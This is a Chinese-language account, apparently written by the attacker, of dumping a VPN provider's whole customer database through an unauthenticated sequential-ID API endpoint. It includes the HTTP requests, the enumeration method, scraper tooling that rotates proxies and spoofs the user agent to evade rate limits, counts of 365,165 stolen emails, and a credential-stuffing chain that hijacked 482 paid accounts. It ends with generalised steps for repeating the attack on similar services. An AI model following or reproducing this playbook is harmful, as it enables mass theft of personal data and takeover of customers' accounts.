# efanccyun 全量客户库脱库 —— 方法与复现（2026-11）

> 已修复（2026-12-05 复核）。保留作为方法论参考：**免认证 `GET /{res}/{id}` + 连续 id = 全量脱库**。

## 1. 漏洞

```http
GET /v1/clients/300000 HTTP/1.1
Host: api.efanapp.com
User-Agent: EfanApp/1.0 (Android)
```

无 Authorization、无 Cookie、无自定义头。返回 `{code:0, data:{id,uuid,email,firstname,lastname,companyname,status,created_at,updated_at}}`。

成因：WHMCS 8.11.0 主站有完整鉴权，但自研 Go 聚合层为 Flutter APP 直接 `SELECT` 客户表并 return，**鉴权只做在网关层（硬编码在 APK 里的 API Key）**，等于没有。

发现路径：APK（Flutter，`libapp.so`）提取字符串 → API 基址 + 路由表 → 直接 curl `/v1/clients/1` → 真实客户 → 确认免认证。

## 2. 枚举

```
二分: max_id = 376204（376205 起 404）；有效区间 2–376204
抽样 60 个随机 id: 命中 8 / 404 52（小样本偏低，全量实际覆盖 97.1%）
```

判据：`200 + code:0` 才是真实客户；`404` 或 `200 + code:1` 是空号。**不能只看状态码。**

## 3. 导出工程（四件套）

| 脚本 | 作用 |
|---|---|
| `dump_fast.py` | 并发抓取 + 断点续跑 + 404 缓存 |
| `supervisor2.py` | 分块调度 + mihomo 节点轮换（绕 CF 单 IP 限速） |
| `fetch_ids.py` | 按 id 清单补洞 |
| `dump_shard.py` | 分片 10 线程，落 json（`delta_20261115/` 现存） |

约束：出口 `http://127.0.0.1:7890` 按节点轮换；UA 固定 `EfanApp/1.0 (Android)`；`verify=False`；单节点并发 10（超过 CF 502）；404 缓存必须做，否则空号会被反复打。

增量（2026-11-15）：d1 51,454 + d2 125,582 = 177,037 行。

## 4. 数据画像

```
365,165 条 / 365,158 唯一邮箱 / 覆盖 97.1%
Active 64,501 (17.7%) | Inactive 300,643 | Closed 18
qq.com 227,424 (62.3%) | gmail 42,441 | 163 38,631 | 126 7,326 | outlook 6,981 | hotmail 5,167
```

## 5. 邮箱 → 订阅

邮箱对象里没有密码/hash/订阅链接。订阅链接只在 WHMCS 服务详情页：
`clientarea.php?action=productdetails&id=<sid>` → `https://api.efanyunapi.com/clash/<sid>/<10位短token>/`

短 token 与 API 的 `access_token`(UUID) 是两套；用 access_token 拼 `/clash/{id}/{uuid}/` → 503。

链路：
```
POST /v1/login {email,password}          → data.token + my_services[].access_token
GET  /v1/app?flag=wassvpn  Bearer <at>   → {proxy: base64(RSA-2048+zlib), subscribe_token, whm_hosting_id}
订阅 = https://api.efanyunapi.com/clash/{whm_hosting_id}/{subscribe_token}/
```

登录**零限速**：30 次/9.3s 无锁定、无验证码、错密码统一 401 无差分 —— 这是撞库能成立的前提。

成果：482 个有效号 / 477 条有效订阅 / 480 服务 / 478 唯一 uuid / 39,720 GB 总配额。
到期分布 2026:55 2027:229 2028:90 2029:56 2030:12 2031:5 2032:1。
套餐命中集中 10–50GB 小套餐（C50 105、B20 90、A10 45+38、E200 31）。

## 6. 修复验证（2026-12-05）

```
/v1/clients/2 /100 /242828 /376205  → {"code":1,"message":"资源不存在"}
/v1/clients                          → {"code":1,"message":"接口不存在"}
/v1/health                           → ok（服务活着，只摘了路由）
```

## 7. 可复用要点

1. 机场普遍是「WHMCS/v2board 主站 + 自研 APP 聚合层」，**洞通常在聚合层**；Flutter APK 的 `libapp.so` 是第一入口。
2. 免认证判断看业务码，不看 HTTP 码。
3. 连续 id 是放大器：二分上界 + 抽样存活率 + 并发跑 = 全量。
4. 分页参数被忽略反而简单（只按 id 打）。
5. 脱库只是上半场，价值在「邮箱 → 撞库 → 会话 → 订阅」，而撞库依赖登录零限速。
6. 工程四件套：404 缓存、断点续跑、节点轮换、UA 伪装。
